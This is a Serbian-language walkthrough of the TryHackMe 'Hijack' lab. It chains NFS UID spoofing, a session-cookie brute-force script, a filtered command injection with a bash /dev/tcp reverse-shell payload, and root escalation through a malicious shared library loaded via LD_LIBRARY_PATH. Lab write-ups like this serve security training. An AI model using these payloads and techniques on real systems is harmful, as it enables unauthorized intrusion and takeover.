---
title: "TryHackMe - Hijack Writeup"
date: 2025-04-13
categories: [ctf]
tags: [ctf, pentest, nmap, web-security]
description: "Writeup za TryHackMe sobu Hijack: od Nmap skena i pogrešno podešenog NFS share-a do FTP kredencijala i daljeg pristupa mašini."
image: /assets/2025/THM/Hijack/logo.png
alt: "tryhackme wallpaper"
---

Kao i uvek, počeo sam `nmap` skenom da pronađem otvorene portove i pokrenute servise na ciljanoj mašini.

```bash 
nmap -sV -vv 10.10.95.234
```


```bash 
PORT     STATE SERVICE REASON         VERSION
21/tcp   open  ftp     syn-ack ttl 63 vsftpd 3.0.3
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    syn-ack ttl 63 Apache httpd 2.4.18 ((Ubuntu))
111/tcp  open  rpcbind syn-ack ttl 63 2-4 (RPC #100000)
2049/tcp open  nfs     syn-ack ttl 63 2-4 (RPC #100003)

Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

```
FTP servis koristi vsftpd 3.0.3. Ova verzija izgleda nema poznate ranjivosti koje mogu da se iskoriste bez kredencijala. Proverio sam anonimnu prijavu:

```bash 
ftp 10.10.95.234
```
Ali anonimni pristup je bio isključen, pa sam nastavio dalje.

Web server na portu 80 prikazao je podrazumevanu Apache stranicu. Na prvi pogled nije bilo ničeg posebnog, pa sam je ostavio za kasnije i pripremio se za dublju proveru, fuzzing direktorijuma i pregled izvornog koda. Na web stranicu ću se vratiti kasnije.

![Hijack](/assets/2025/THM/Hijack/4.png)  

**Port 111 - RPCBind** 
je servis koji mapira brojeve Remote Procedure Call (RPC) programa na mrežne adrese. Služi kao imenik za druge servise zasnovane na RPC-u. Sam po sebi nije opasan, ali u kombinaciji sa nečim kao što je NFS (koji imamo na portu 2049) može da omogući iskorišćavanje ozbiljnih pogrešnih podešavanja.

**Port 2049 - NFS (Network File System)**
omogućava korisnicima da preko mreže pristupe udaljenim fajl sistemima, gotovo kao da su lokalni folderi. Ako je NFS pogrešno podešen, može da dozvoli neautentifikovanim korisnicima da montiraju izvezene direktorijume, što može da otkrije osetljive fajlove ili čak home direktorijume korisnika.


### Iskorišćavanje NFS-a
Sledeće proveravam dostupne NFS share-ove pomoću:

```bash 
showmount -e 10.10.95.234
```
Ako neki share može da se montira, to bi mogla da bude prva prava ulazna tačka u mašinu.

Dobio sam jedan share:

```bash 
Export list for 10.10.95.234:
/mnt/share *
```
Napravio sam lokalni direktorijum u /tmp da montiram NFS share:

```bash 
mkdir /tmp/hijack
sudo mount -t nfs 10.10.95.234:/mnt/share /tmp/hijack

```
Montiranje je uspelo i mogao sam da vidim fajlove unutar share-a. Međutim, kada sam pokušao da ih otvorim ili pročitam, dobio sam permission denied greške. Prvo sam mislio da su fajlovi jednostavno zaključani, a onda sam shvatio da se NFS za dozvole često oslanja na poklapanje UID/GID (user ID i group ID) između udaljenog i lokalnog sistema.

![Hijack](/assets/2025/THM/Hijack/16.png) 

Malo sam guglao i saznao da mogu da pristupim fajlovima ako uskladim UID sa originalnim vlasnikom fajla. Zato sam lokalno napravio novog korisnika sa istim UID-om:

```bash 
sudo useradd -u 1003 hijack
su hijack
```
Nakon prelaska na tog korisnika vratio sam se u montirani NFS folder i sada sam imao pristup! Unutra sam pronašao nekoliko veoma korisnih fajlova.

![Hijack](/assets/2025/THM/Hijack/1.png) 

Pronašao sam fajl `for_employees.txt` koji je sadržao FTP kredencijale u čistom tekstu.  

### FTP pristup

Prijavio sam se kredencijalima iz for_employees.txt i otkrio nekoliko zanimljivih fajlova. Preuzeo sam ih preko FTP-a i pregledao njihov sadržaj.

![Hijack](/assets/2025/THM/Hijack/2.png)

Jedan od fajlova je sadržao kratku belešku o ograničavanju broja pokušaja prijave, što je ukazivalo na postojanje brute-force zaštite. Drugi fajl je sadržao niz lozinki koje bi kasnije mogle da budu korisne.

![Hijack](/assets/2025/THM/Hijack/3.png)

![Hijack](/assets/2025/THM/Hijack/8.png)

### Enumeracija web aplikacije

Zatim sam se vratio na sajt da potražim moguće ranjivosti. Počeo sam sa nekoliko podrazumevanih kredencijala. Kada sam kao korisničko ime uneo admin, sajt je odgovorio sa `The password you entered is not valid`, a za nasumična korisnička imena odgovor je bio `no account found with that username`. To je jasno pokazalo da admin nalog postoji.

![Hijack](/assets/2025/THM/Hijack/6.png)

![Hijack](/assets/2025/THM/Hijack/5.png)

Zbog ranije pomenute brute-force zaštite odlučio sam da ne pokušavam password spraying. Umesto toga sam pokušao enumeraciju direktorijuma, ali to nije otkrilo ništa korisno.

Zato sam pokrenuo Burp Suite da istražim dublje. Dok sam presretao zahteve, primetio sam nešto neobično u PHPSESSID kolačiću, izgledao je kao da je enkodiran u Base64.

![Hijack](/assets/2025/THM/Hijack/7.png)

Kada sam ga dekodirao, shvatio sam da sadrži kredencijale naloga koji sam ranije napravio. Još zanimljivije, lozinka je bila sačuvana kao MD5 hash. Uzeo sam listu lozinki i pomoću Python skripte uradio brute-force.

```bash
import hashlib
import base64
import requests

target_url = "http://10.10.95.234/administration.php"

with open("passwords_list.txt", 'r') as password_file:
    password_candidates = [pwd.strip() for pwd in password_file.readlines()]

initial_response = requests.get(target_url)
print(initial_response)

for password_guess in password_candidates:
    md5_result = hashlib.md5(password_guess.encode('utf-8')).hexdigest().encode('utf-8')
    combined_value = b'admin:' + md5_result
    session_value = base64.b64encode(combined_value).decode()

    print(session_value)

    request_headers = {
        "Cookie": f"PHPSESSID={session_value}"
    }

    response = requests.get(target_url, headers=request_headers)

    if len(response.text) > 51:
        print("[+] Valid password found!")
        print("Password:", password_guess)
        print("Session Cookie:", session_value)
        break

```
Da bih zaobišao ograničenje prijave, pokušao sam da ubacim ispravan session kolačić direktno u zaglavlja zahteva. Koristio sam Python skriptu koju je generisao ChatGPT da automatizujem ovaj proces. Skripta čita listu mogućih lozinki, svaku hešira pomoću MD5, a zatim rezultat zajedno sa korisničkim imenom (admin) enkodira u Base64 string. Taj string oponaša format PHPSESSID kolačića koji aplikacija koristi.

Nakon pokretanja skripte pronašao sam ispravnu lozinku za admin nalog. Sa njom sam mogao da se prijavim kroz običnu formu, ali sam isprobao i da jednostavno kopiram generisanu PHPSESSID vrednost i nalepim je u pregledač kroz Inspect Element.

![Hijack](/assets/2025/THM/Hijack/9.png)

![Hijack](/assets/2025/THM/Hijack/10.png)

### Web shell i command injection

Admin panel je imao jednostavno polje za proveru statusa servisa. Po izgledu je delovalo da u pozadini pokreće sistemsku komandu (verovatno nešto kao systemctl status ili service <name> status).

Tada mi je na pamet pao command injection. Počeo sam da testiram osnovne payload-e kao što su `;id` i `|`, ali nisu radili. Bilo je jasno da se neki karakteri filtriraju.

[Command Injection Payloads GitHub Repo](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)

![Hijack](/assets/2025/THM/Hijack/11.png)

Da bih istražio dublje, pogledao sam GitHub repo sa listom command injection payload-a i počeo redom da ih isprobavam. Nakon nekoliko testova otkrio sam da se backtick karakteri (`) i subshell sintaksa ($() ) ne filtriraju. To je značilo da i dalje mogu da ubacim komande tim metodama, iako su neki karakteri blokirani.

![Hijack](/assets/2025/THM/Hijack/12.png)

 Napravio sam payload koji koristi `bash -c` da dobijem reverse shell. Evo payload-a:

[pentestmonkey](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)

```bash
`bash -c "bash -i >& /dev/tcp/<my-machine-ip>/4444 0>&1"`
```
Nalepio sam ga u polje i poslao. Pre toga sam na svojoj mašini pokrenuo listener:

```bash
nc -lvnp 4444
```
Čim sam poslao payload, dobio sam reverse shell konekciju sa ciljane mašine.

![Hijack](/assets/2025/THM/Hijack/13.png)

Kada sam dobio reverse shell kao `www-data`, prvo sam ga unapredio u pravi TTY shell radi lakšeg kretanja i izvršavanja komandi:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```
Provera verzije Python-a:

```bash
which python
```
Nakon stabilizacije shell-a počeo sam da istražujem sistem. U `/home` sam pronašao dva korisnička direktorijuma: `ftpuser` i `rick`. Međutim, samo je korisnik `rick` izgleda imao ograničen pristup, nisam mogao direktno da izlistam niti otvorim sve.

Pre daljeg istraživanja pogledao sam web root na `/var/www/html` i primetio zanimljiv fajl: `config.php`. U njemu sam pronašao kredencijale za MySQL bazu:

```bash
cat config.php
<?php
$servername = "localhost";
$username = "rick";
$password = "-------------------";
$dbname = "hijack";

// Create connection
$mysqli = new mysqli($servername, $username, $password, $dbname);

// Check connection
if ($mysqli->connect_error) {
  die("Connection failed: " . $mysqli->connect_error);
}
?>
```
Pretpostavio sam da se isti kredencijali možda koriste i na drugom mestu, pa sam pokušao da pomoću njih pređem na korisnika rick:

```bash
su rick
```
Kredencijali su radili i uspešno sam prešao na korisnika rick. Zatim sam otišao u /home/rick i pronašao prvi flag:

```bash
rick@Hijack:~$ cat user.txt
cat user.txt
THM{fdc8-----------------------}
```
### Eskalacija privilegija

Kada sam dobio pristup kao korisnik rick, proverio sam koje komande može da izvršava sa povišenim privilegijama pokretanjem `sudo -l`.

```bash
Matching Defaults entries for rick on Hijack:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    env_keep+=LD_LIBRARY_PATH

User rick may run the following commands on Hijack:
    (root) /usr/sbin/apache2 -f /etc/apache2/apache2.conf -d /etc/apache2

```
To pokazuje da korisnik rick može da pokrene Apache HTTP server `apache2` kao root korisnik, sa prilagođenim konfiguracionim fajlom `-f` i document root direktorijumom `-d`. Ključno je to što se Apache pokreće kao root, a mi možemo da utičemo na njegovo ponašanje kroz konfiguraciju ili module.

To otvara vrata za eskalaciju privilegija zloupotrebom Apache konfiguracije ili promenljivih okruženja, kao što je `LD_LIBRARY_PATH`, koja se zadržava zbog podešavanja `env_keep+=LD_LIBRARY_PATH`. Ova promenljiva može da se iskoristi za učitavanje maliciozne deljene biblioteke, što nam omogućava da kao root izvršimo proizvoljan kod kada se Apache pokrene.

[sudo-privilege-escalation-by-overriding-shared-library](https://exploit-notes.hdks.org/exploit/linux/privilege-escalation/sudo/sudo-privilege-escalation-by-overriding-shared-library/)

Da bih ovo iskoristio, sledećom tehnikom sam napravio maliciozni shared object koji pokreće root shell:

#### 1. Pronalaženje ciljane biblioteke pomoću `ldd` 
Da bih utvrdio koje deljene biblioteke koristi apache2, pokrenuo sam:

```bash
ldd /usr/sbin/apache2
```
```bash
	linux-vdso.so.1 =>  (0x00007ffff95eb000)
	libpcre.so.3 => /lib/x86_64-linux-gnu/libpcre.so.3 (0x00007f40b42a6000)
	libaprutil-1.so.0 => /usr/lib/x86_64-linux-gnu/libaprutil-1.so.0 (0x00007f40b407f000)
	libapr-1.so.0 => /usr/lib/x86_64-linux-gnu/libapr-1.so.0 (0x00007f40b3e4d000)
	libpthread.so.0 => /lib/x86_64-linux-gnu/libpthread.so.0 (0x00007f40b3c30000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f40b3866000)
	libcrypt.so.1 => /lib/x86_64-linux-gnu/libcrypt.so.1 (0x00007f40b362e000)
	libexpat.so.1 => /lib/x86_64-linux-gnu/libexpat.so.1 (0x00007f40b3405000)
	libuuid.so.1 => /lib/x86_64-linux-gnu/libuuid.so.1 (0x00007f40b3200000)
	libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007f40b2ffc000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f40b47bb000)

```
U ispisu sam video ovaj red:

```bash
libcrypt.so.1 => /lib/x86_64-linux-gnu/libcrypt.so.1
```

To je značilo da Apache dinamički linkuje libcrypt.so.1, pa ako svoju verziju ove biblioteke stavimo na prilagođenu putanju, pomoću LD_LIBRARY_PATH možemo da nateramo Apache da je učita kao root.

#### 2. Pravljenje malicioznog shared object-a

Napisao sam maliciozni C fajl koji oponaša ponašanje libcrypt.so.1, ali preuzima izvršavanje:

```bash
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void _init(void) {
    unsetenv("LD_LIBRARY_PATH");
    setuid(0);
    setgid(0);
    system("/bin/bash");
}

```
Sačuvao sam ga kao `/tmp/exploit.c`, a zatim ga kompajlirao:

```bash
gcc -fPIC -shared -o /tmp/libcrypt.so.1 /tmp/exploit.c
```

#### 3. Hostovanje i prenos payload-a
Da bih kompajlirani shared object preneo na ciljanu mašinu, na svojoj mašini sam pokrenuo jednostavan HTTP server:

```bash
python3 -m http.server 80
```
Zatim sam na ciljanoj mašini preuzeo fajl pomoću `wget`:

```bash
wget http://<my-local-ip>/exploit.c -O /tmp/exploit.c
```
#### 4. Iskorišćavanje Apache2 preko LD_LIBRARY_PATH
Na kraju sam pokrenuo Apache sa okruženjem koje pokazuje na moju malicioznu biblioteku:

```bash
sudo LD_LIBRARY_PATH=/tmp apache2 -f /etc/apache2/apache2.conf -d /etc/apache2
```
Kao što sam očekivao, Apache je učitao `libcrypt.so.1` iz `/tmp`, izvršio `_init()` i dao mi root shell.

```bash
root@Hijack:/root# cat root.txt
HIJACK
THM{b91e---------------}
```
Hvala ti što si odvojio vreme da pročitaš moj writeup za **TryHackMe Hijack**. Nadam se da ti je bio od pomoći.

---


